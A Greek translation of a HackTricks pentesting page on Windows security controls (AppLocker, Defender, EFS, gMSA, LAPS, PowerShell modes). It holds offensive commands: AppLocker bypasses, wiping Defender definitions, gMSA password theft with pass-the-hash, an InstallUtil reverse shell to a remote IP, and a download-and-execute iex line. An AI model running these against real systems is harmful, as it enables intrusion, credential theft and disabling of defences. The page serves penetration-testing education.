# <span class="translation-source-anchor" id="windows-security-controls"></span>Μηχανισμοί ασφαλείας των Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Πολιτική AppLocker

Η λίστα επιτρεπόμενων εφαρμογών είναι ένας κατάλογος εγκεκριμένων εφαρμογών λογισμικού ή εκτελέσιμων αρχείων που επιτρέπεται να υπάρχουν και να εκτελούνται σε ένα σύστημα. Στόχος είναι η προστασία του περιβάλλοντος από επιβλαβές κακόβουλο λογισμικό και μη εγκεκριμένο λογισμικό που δεν ανταποκρίνεται στις συγκεκριμένες επιχειρηματικές ανάγκες ενός οργανισμού.

Το [AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) είναι η **λύση της Microsoft για τη δημιουργία λίστας επιτρεπόμενων εφαρμογών** και παρέχει στους διαχειριστές συστημάτων έλεγχο σχετικά με το στους διαχειριστές έλεγχο ως προς το **ποιες εφαρμογές και ποια αρχεία μπορούν να εκτελούν οι χρήστες**. Παρέχει **λεπτομερή έλεγχο** των εκτελέσιμων αρχείων, των σεναρίων, των αρχείων εγκατάστασης των Windows, των DLL, των πακεταρισμένων εφαρμογών και των προγραμμάτων εγκατάστασης πακεταρισμένων εφαρμογών.\
Οι οργανισμοί συχνά **αποκλείουν τα cmd.exe και PowerShell.exe** και την πρόσβαση εγγραφής σε ορισμένους καταλόγους, **αλλά όλα αυτά μπορούν να παρακαμφθούν**.

### <span class="translation-source-anchor" id="check"></span>Έλεγχος

Έλεγχος των αρχείων/επεκτάσεων που βρίσκονται στη λίστα αποκλεισμού/επιτρεπόμενων:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

Αυτή η διαδρομή μητρώου περιέχει τις ρυθμίσεις παραμέτρων και τις πολιτικές που εφαρμόζει το AppLocker, επιτρέποντας την επισκόπηση του τρέχοντος συνόλου κανόνων που επιβάλλονται στο σύστημα:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Παράκαμψη

- Χρήσιμοι **εγγράψιμοι φάκελοι** για την παράκαμψη της πολιτικής AppLocker: Αν το AppLocker επιτρέπει την εκτέλεση οτιδήποτε μέσα στο `C:\Windows\System32` ή στο `C:\Windows`, υπάρχουν **εγγράψιμοι φάκελοι** που μπορείτε να χρησιμοποιήσετε για να **παρακάμψετε αυτήν την πολιτική**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Τα κοινώς **έμπιστα** δυαδικά αρχεία [**«LOLBAS»**](https://lolbas-project.github.io/) μπορούν επίσης να φανούν χρήσιμα για την παράκαμψη του AppLocker.
- **Οι κακογραμμένοι κανόνες μπορούν επίσης να παρακαμφθούν**
  - Για παράδειγμα, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, μπορείτε να δημιουργήσετε έναν **φάκελο με όνομα `allowed`** οπουδήποτε και θα επιτρέπεται.
  - Οι οργανισμοί συχνά επικεντρώνονται επίσης στον **αποκλεισμό του εκτελέσιμου αρχείου `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, αλλά ξεχνούν τις **άλλες** [**θέσεις των εκτελέσιμων αρχείων PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), όπως το `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` ή το `PowerShell_ISE.exe`.
- Η **επιβολή περιορισμών στα DLL ενεργοποιείται πολύ σπάνια** , λόγω του πρόσθετου φόρτου που μπορεί να επιφέρει σε ένα σύστημα και των δοκιμών που απαιτούνται για να διασφαλιστεί ότι δεν θα προκληθούν προβλήματα. Επομένως, η χρήση **DLL ως κερκόπορτας θα βοηθήσει στην παράκαμψη του AppLocker**.
- Μπορείτε να χρησιμοποιήσετε το [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ή το [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) για να **εκτελέσετε κώδικα PowerShell** σε οποιαδήποτε διεργασία και να παρακάμψετε το AppLocker. Για περισσότερες πληροφορίες, δείτε: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Αποθήκευση διαπιστευτηρίων

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Διαχειριστής λογαριασμών ασφαλείας (SAM)

Τα τοπικά διαπιστευτήρια βρίσκονται σε αυτό το αρχείο· οι κωδικοί πρόσβασης είναι κατακερματισμένοι.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Τοπική αρχή ασφαλείας (LSA) – LSASS

Τα **διαπιστευτήρια** (σε κατακερματισμένη μορφή) **αποθηκεύονται** στη **μνήμη** αυτού του υποσυστήματος για σκοπούς ενιαίας σύνδεσης (Single Sign-On).\
Το **LSA** διαχειρίζεται την τοπική **πολιτική ασφαλείας** (πολιτική κωδικών πρόσβασης, δικαιώματα χρηστών...), τον **έλεγχο ταυτότητας**, τα **διακριτικά πρόσβασης**...\
Το LSA είναι αυτό που θα **ελέγξει** αν τα παρεχόμενα διαπιστευτήρια υπάρχουν στο αρχείο **SAM** (για τοπική σύνδεση) και θα **επικοινωνήσει** με τον **ελεγκτή τομέα** για να ελέγξει την ταυτότητα ενός χρήστη τομέα.

Τα **διαπιστευτήρια** **αποθηκεύονται** μέσα στη **διεργασία LSASS**: εισιτήρια Kerberos, κατακερματισμοί NT και LM, κωδικοί πρόσβασης που αποκρυπτογραφούνται εύκολα.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Μυστικά LSA

Το LSA μπορεί να αποθηκεύσει ορισμένα διαπιστευτήρια στον δίσκο:

- Κωδικός πρόσβασης του λογαριασμού υπολογιστή του Active Directory (μη προσβάσιμος ελεγκτής τομέα).
- Κωδικοί πρόσβασης λογαριασμών υπηρεσιών των Windows
- Κωδικοί πρόσβασης για προγραμματισμένες εργασίες
- Άλλα (κωδικός πρόσβασης εφαρμογών IIS...)

### NTDS.dit

Είναι η βάση δεδομένων του Active Directory. Υπάρχει μόνο στους ελεγκτές τομέα.

## Defender

Το [**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) είναι ένα antivirus που διατίθεται στα Windows 10 και Windows 11, καθώς και σε εκδόσεις του Windows Server. **Μπλοκάρει** κοινά εργαλεία δοκιμών διείσδυσης, όπως το **`WinPEAS`**. Ωστόσο, υπάρχουν τρόποι να **παρακαμφθούν αυτές οι προστασίες**.

### <span class="translation-source-anchor" id="check-1"></span>Έλεγχος

Για να ελέγξετε την **κατάσταση** του **Defender** , μπορείτε να εκτελέσετε το cmdlet PS **`Get-MpComputerStatus`** (ελέγξτε την τιμή του **`RealTimeProtectionEnabled`** για να διαπιστώσετε αν είναι ενεργό):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Για να το απαριθμήσετε, μπορείτε επίσης να εκτελέσετε:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Κρυπτογραφημένο σύστημα αρχείων (EFS)

Το EFS προστατεύει τα αρχεία μέσω κρυπτογράφησης, χρησιμοποιώντας ένα **συμμετρικό κλειδί** που ονομάζεται **Κλειδί κρυπτογράφησης αρχείου (FEK)**. Αυτό το κλειδί κρυπτογραφείται με το **δημόσιο κλειδί** του χρήστη και αποθηκεύεται στην **εναλλακτική ροή δεδομένων** $EFS του κρυπτογραφημένου αρχείου. Όταν απαιτείται αποκρυπτογράφηση, το αντίστοιχο **ιδιωτικό κλειδί** του ψηφιακού πιστοποιητικού του χρήστη χρησιμοποιείται για την αποκρυπτογράφηση του FEK από τη ροή $EFS. Περισσότερες λεπτομέρειες μπορείτε να βρείτε [εδώ](https://en.wikipedia.org/wiki/Encrypting_File_System).

Οι **περιπτώσεις αποκρυπτογράφησης χωρίς ενέργεια του χρήστη** περιλαμβάνουν:

- Όταν αρχεία ή φάκελοι μετακινούνται σε σύστημα αρχείων που δεν υποστηρίζει EFS, όπως το [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), αποκρυπτογραφούνται αυτόματα.
- Τα κρυπτογραφημένα αρχεία που αποστέλλονται μέσω δικτύου με το πρωτόκολλο SMB/CIFS αποκρυπτογραφούνται πριν από τη μετάδοση.

Αυτή η μέθοδος κρυπτογράφησης επιτρέπει στον κάτοχο **διαφανή πρόσβαση** στα κρυπτογραφημένα αρχεία. Ωστόσο, η απλή αλλαγή του κωδικού πρόσβασης του κατόχου και η σύνδεση δεν επιτρέπουν την αποκρυπτογράφηση.

**Βασικά σημεία**:

- Το EFS χρησιμοποιεί ένα συμμετρικό FEK, το οποίο κρυπτογραφείται με το δημόσιο κλειδί του χρήστη.
- Για την αποκρυπτογράφηση χρησιμοποιείται το ιδιωτικό κλειδί του χρήστη, ώστε να αποκτηθεί πρόσβαση στο FEK.
- Η αυτόματη αποκρυπτογράφηση πραγματοποιείται υπό συγκεκριμένες συνθήκες, όπως κατά την αντιγραφή σε FAT32 ή τη μετάδοση μέσω δικτύου.
- Ο κάτοχος έχει πρόσβαση στα κρυπτογραφημένα αρχεία χωρίς επιπλέον βήματα.

### <span class="translation-source-anchor" id="check-efs-info"></span>Έλεγχος πληροφοριών EFS

Ελέγξτε αν ένας **χρήστης** έχει **χρησιμοποιήσει** αυτήν την **υπηρεσία** , ελέγχοντας αν υπάρχει αυτή η διαδρομή:`C:\users\<username>\appdata\roaming\Microsoft\Protect`

Ελέγξτε **ποιος** έχει **πρόσβαση** στο αρχείο χρησιμοποιώντας την εντολή cipher /c \<file>\
Μπορείτε επίσης να χρησιμοποιήσετε τις εντολές `cipher /e` και `cipher /d` μέσα σε έναν φάκελο, για να **κρυπτογραφήσετε** και να **αποκρυπτογραφήσετε** όλα τα αρχεία

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Αποκρυπτογράφηση αρχείων EFS

#### <span class="translation-source-anchor" id="being-authority-system"></span>Ως εξουσιοδοτημένο σύστημα

Για αυτήν τη μέθοδο απαιτείται ο **χρήστης-θύμα** να **εκτελεί** μια **διεργασία** στον κεντρικό υπολογιστή. Αν ισχύει αυτό, χρησιμοποιώντας μια συνεδρία `meterpreter` μπορείτε να υποδυθείτε το διακριτικό πρόσβασης της διεργασίας του χρήστη (`impersonate_token` από το `incognito`). Ή μπορείτε απλώς να `migrate` στη διεργασία του χρήστη.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Γνωρίζοντας τον κωδικό πρόσβασης του χρήστη

Η τεκμηρίωση του Mimikatz εξηγεί πώς να εισαγάγετε το υλικό πιστοποιητικού/ιδιωτικού κλειδιού του χρήστη και να αποκρυπτογραφήσετε αρχεία που προστατεύονται με EFS, όταν είναι γνωστός ο κωδικός πρόσβασης.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Λογαριασμοί υπηρεσίας ομάδας με διαχείριση (gMSA)

Η Microsoft ανέπτυξε τους **λογαριασμούς υπηρεσίας ομάδας με διαχείριση (gMSA)** για να απλοποιήσει τη διαχείριση λογαριασμών υπηρεσίας στις υποδομές IT. Σε αντίθεση με τους παραδοσιακούς λογαριασμούς υπηρεσίας, στους οποίους συχνά είναι ενεργοποιημένη η ρύθμιση «**Ο κωδικός πρόσβασης δεν λήγει ποτέ**», οι gMSA προσφέρουν μια ασφαλέστερη και πιο εύχρηστη λύση:

- **Αυτόματη διαχείριση κωδικών πρόσβασης**: Οι gMSA χρησιμοποιούν έναν σύνθετο κωδικό πρόσβασης 240 χαρακτήρων, ο οποίος αλλάζει αυτόματα σύμφωνα με την πολιτική του τομέα ή του υπολογιστή. Αυτή η διαδικασία διεκπεραιώνεται από την Υπηρεσία διανομής κλειδιών της Microsoft (KDC), εξαλείφοντας την ανάγκη για μη αυτόματες ενημερώσεις κωδικών πρόσβασης.
- **Ενισχυμένη ασφάλεια**: Αυτοί οι λογαριασμοί δεν επηρεάζονται από κλειδώματα και δεν μπορούν να χρησιμοποιηθούν για διαδραστικές συνδέσεις, γεγονός που ενισχύει την ασφάλειά τους.
- **Υποστήριξη πολλών κεντρικών υπολογιστών**: Οι gMSA μπορούν να χρησιμοποιούνται από κοινού σε πολλούς κεντρικούς υπολογιστές, καθιστώντας τους ιδανικούς για υπηρεσίες που εκτελούνται σε πολλούς διακομιστές.
- **Δυνατότητα προγραμματισμένων εργασιών**: Σε αντίθεση με τους διαχειριζόμενους λογαριασμούς υπηρεσίας, οι gMSA υποστηρίζουν την εκτέλεση προγραμματισμένων εργασιών.
- **Απλοποιημένη διαχείριση SPN**: Το σύστημα ενημερώνει αυτόματα το Service Principal Name (SPN) όταν αλλάζουν τα στοιχεία sAMaccount ή το όνομα DNS του υπολογιστή, απλοποιώντας έτσι τη διαχείριση των SPN.

Οι κωδικοί πρόσβασης των gMSA αποθηκεύονται στην ιδιότητα LDAP _**msDS-ManagedPassword**_ και επαναφέρονται αυτόματα κάθε 30 ημέρες από τους ελεγκτές τομέα (DC). Αυτός ο κωδικός πρόσβασης, ένα κρυπτογραφημένο blob δεδομένων γνωστό ως [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e), μπορεί να ανακτηθεί μόνο από εξουσιοδοτημένους διαχειριστές και τους διακομιστές στους οποίους είναι εγκατεστημένα τα gMSA, διασφαλίζοντας ένα ασφαλές περιβάλλον. Για την πρόσβαση σε αυτές τις πληροφορίες απαιτείται ασφαλής σύνδεση, όπως LDAPS, ή η σύνδεση πρέπει να έχει πιστοποιηθεί με «Sealing & Secure».

![Αναμετάδοση ελέγχου ταυτότητας NTLM για ανάκτηση κωδικού πρόσβασης gMSA](../../images/asd1.png)<sup>[[1]](#references)</sup>

Μπορείτε να διαβάσετε αυτόν τον κωδικό πρόσβασης με το [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**<sup>[[2]](#references)</sup>

```
/GMSAPasswordReader --AccountName jkohler
```

[**Βρείτε περισσότερες πληροφορίες στην αρχειοθετημένη αρχική έρευνα**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/).<sup>[[1]](#references)</sup>

Η ίδια έρευνα εξηγεί πώς μια **επίθεση αναμετάδοσης NTLM** μπορεί να αποκτήσει έναν **κωδικό πρόσβασης gMSA** όταν η αναμεταδιδόμενη αρχή έχει εξουσιοδότηση να διαβάσει το `msDS-ManagedPassword`.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>Κατάχρηση αλυσιδωτών δικαιωμάτων ACL για ανάγνωση του διαχειριζόμενου κωδικού πρόσβασης gMSA (GenericAll -> ReadGMSAPassword)

Σε πολλά περιβάλλοντα, χρήστες με χαμηλά προνόμια μπορούν να αποκτήσουν πρόσβαση στα μυστικά gMSA χωρίς να παραβιάσουν τον DC, εκμεταλλευόμενοι εσφαλμένα ρυθμισμένα ACL αντικειμένων:<sup>[[3]](#references)</sup>

- Σε μια ομάδα που μπορείτε να ελέγχετε (π.χ. μέσω GenericAll/GenericWrite) έχει εκχωρηθεί το δικαίωμα `ReadGMSAPassword` σε ένα gMSA.
- Προσθέτοντας τον εαυτό σας σε αυτήν την ομάδα, αποκτάτε το δικαίωμα ανάγνωσης του blob `msDS-ManagedPassword` του gMSA μέσω LDAP και εξαγωγής αξιοποιήσιμων διαπιστευτηρίων NTLM.

Τυπική ροή εργασίας:

1) Εντοπίστε τη διαδρομή με το BloodHound και επισημάνετε τις αρχές πρόσβασης που έχετε κατακτήσει ως Owned. Αναζητήστε ακμές όπως:
   - ΟμάδαA GenericAll -> ΟμάδαB; ΟμάδαB ReadGMSAPassword -> gMSA

2) Προσθέστε τον εαυτό σας στην ενδιάμεση ομάδα που ελέγχετε (παράδειγμα με το bloodyAD):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) Διαβάστε τον διαχειριζόμενο κωδικό πρόσβασης gMSA μέσω LDAP και εξαγάγετε το hash NTLM. Το NetExec αυτοματοποιεί την εξαγωγή του `msDS-ManagedPassword` και τη μετατροπή του σε NTLM:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) Πιστοποιηθείτε ως το gMSA χρησιμοποιώντας το hash NTLM (δεν χρειάζεται κωδικός απλού κειμένου). Αν ο λογαριασμός ανήκει στην ομάδα Remote Management Users, το WinRM θα λειτουργήσει απευθείας:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- Για τις αναγνώσεις του `msDS-ManagedPassword` μέσω LDAP απαιτείται sealing (π.χ. LDAPS/sign+seal). Τα εργαλεία το χειρίζονται αυτόματα.
- Συχνά εκχωρούνται στα gMSA τοπικά δικαιώματα, όπως το WinRM· επαληθεύστε τη συμμετοχή σε ομάδες (π.χ. Remote Management Users) για να σχεδιάσετε την πλευρική μετακίνηση.
- Αν χρειάζεστε μόνο το blob για να υπολογίσετε μόνοι σας το NTLM, δείτε τη δομή MSDS-MANAGEDPASSWORD_BLOB.

Μια άλλη διαδρομή μέσω ACL είναι η εκχώρηση δικαιώματος εγγραφής στο ίδιο το αντικείμενο gMSA. Το `msDS-GroupMSAMembership` είναι ο περιγραφέας ασφαλείας που χρησιμοποιείται για να καθοριστεί ποιες αρχές μπορούν να ανακτήσουν τον διαχειριζόμενο κωδικό πρόσβασης. Το GUID σχήματός του είναι `888eedd6-ce04-df40-b462-b8a50e41ba38`. Ένα ακριβές ACE `WriteProperty` σε αυτό το χαρακτηριστικό για μια ομάδα που ελέγχετε μπορεί να αποτελέσει υποψήφια λύση για την αλλαγή της λίστας αναγνωστών· αυτό διαφέρει από το να είστε ήδη καταχωρισμένοι ως αναγνώστης. Επιβεβαιώστε ολόκληρη την DACL, τα ACE άρνησης και τα κληρονομημένα ACE, καθώς και τα πραγματικά δικαιώματα, πριν θεωρήσετε ότι η διαδρομή μπορεί να χρησιμοποιηθεί. Μια νέα συμμετοχή σε ομάδα απαιτεί επίσης ανανέωση του διακριτικού/της συνεδρίας πριν επιχειρήσετε ανάγνωση κωδικού πρόσβασης.<sup>[[7]](#references)</sup>



## LAPS

Η **Λύση Κωδικών Πρόσβασης Τοπικού Διαχειριστή (LAPS)**, διαθέσιμη για λήψη από τη [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899), επιτρέπει τη διαχείριση των κωδικών πρόσβασης των τοπικών λογαριασμών διαχειριστή. Αυτοί οι κωδικοί πρόσβασης, οι οποίοι είναι **τυχαίοι**, μοναδικοί και **αλλάζουν τακτικά**, αποθηκεύονται κεντρικά στο Active Directory. Η πρόσβαση σε αυτούς τους κωδικούς πρόσβασης περιορίζεται μέσω ACL σε εξουσιοδοτημένους χρήστες. Με τη χορήγηση επαρκών δικαιωμάτων, παρέχεται η δυνατότητα ανάγνωσης των κωδικών πρόσβασης των τοπικών διαχειριστών.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Λειτουργία περιορισμένης γλώσσας PS

Η [**Λειτουργία περιορισμένης γλώσσας**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) του PowerShell **περιορίζει πολλές από τις δυνατότητες** που απαιτούνται για την αποτελεσματική χρήση του PowerShell, όπως τον αποκλεισμό αντικειμένων COM, την αποδοχή μόνο εγκεκριμένων τύπων .NET, τις ροές εργασιών που βασίζονται σε XAML, τις κλάσεις PowerShell και άλλα.

### <span class="translation-source-anchor" id="check-2"></span>**Έλεγχος**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Παράκαμψη

```bash
#Easy bypass
Powershell -version 2
```

Σε τρέχουσες εκδόσεις των Windows, αυτή η παράκαμψη δεν λειτουργεί πλέον, αλλά μπορείτε να χρησιμοποιήσετε το [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Για τη μεταγλώττισή του, ίσως χρειαστεί** **να** _**προσθέσετε μια αναφορά**_ -> _Αναζήτηση_ ->_Αναζήτηση_ -> προσθέστε `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` και **αλλάξτε το έργο σε .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Άμεση παράκαμψη:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Αντίστροφο κέλυφος:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Μπορείτε να χρησιμοποιήσετε το [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ή το [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) για να **εκτελέσετε κώδικα Powershell** σε οποιαδήποτε διεργασία και να παρακάμψετε την περιορισμένη λειτουργία. Για περισσότερες πληροφορίες, δείτε: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Πολιτική εκτέλεσης PS

Από προεπιλογή, έχει οριστεί σε **περιορισμένη.** Οι κύριοι τρόποι παράκαμψης αυτής της πολιτικής:

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Περισσότερες πληροφορίες θα βρείτε [εδώ](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Διεπαφή παρόχου υποστήριξης ασφάλειας (SSPI)

Είναι το API που μπορεί να χρησιμοποιηθεί για την πιστοποίηση της ταυτότητας χρηστών.

Το SSPI επιλέγει ένα κατάλληλο πρωτόκολλο ελέγχου ταυτότητας για δύο μηχανές που επικοινωνούν, προτιμώντας το Kerberos όταν είναι διαθέσιμο. Αυτά τα πρωτόκολλα υλοποιούνται από παρόχους υποστήριξης ασφαλείας (SSP), οι οποίοι εγκαθίστανται ως DLL στα Windows· και τα δύο μέρη πρέπει να υποστηρίζουν τον πάροχο που επιλέχθηκε μέσω διαπραγμάτευσης.

### <span class="translation-source-anchor" id="main-ssps"></span>Κύριοι SSP

- **Kerberos**: Η προτιμώμενη επιλογή
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** και **NTLMv2**: Για λόγους συμβατότητας
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Διακομιστές ιστού και LDAP, ο κωδικός πρόσβασης σε μορφή κατακερματισμού MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL και TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Χρησιμοποιείται για τη διαπραγμάτευση του πρωτοκόλλου που θα χρησιμοποιηθεί (Kerberos ή NTLM, με προεπιλογή το Kerberos)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Η διαπραγμάτευση μπορεί να προτείνει πολλές μεθόδους ή μόνο μία.

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Έλεγχος λογαριασμού χρήστη

Ο [Έλεγχος λογαριασμού χρήστη (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) είναι μια δυνατότητα που ενεργοποιεί μια **προτροπή συγκατάθεσης για ενέργειες με αυξημένα δικαιώματα**.


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Αναμετάδοση για gMSA – cube0x0 (Αρχείο Διαδικτύου)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf: gMSA μέσω αλυσιδωτής χρήσης δικαιωμάτων στο WinRM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – Παράκαμψη του AppLocker και της λειτουργίας περιορισμένης γλώσσας του PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – 15 τρόποι παράκαμψης της πολιτικής εκτέλεσης του PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [howto ~ αποκρυπτογράφηση αρχείων EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft - χαρακτηριστικό ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
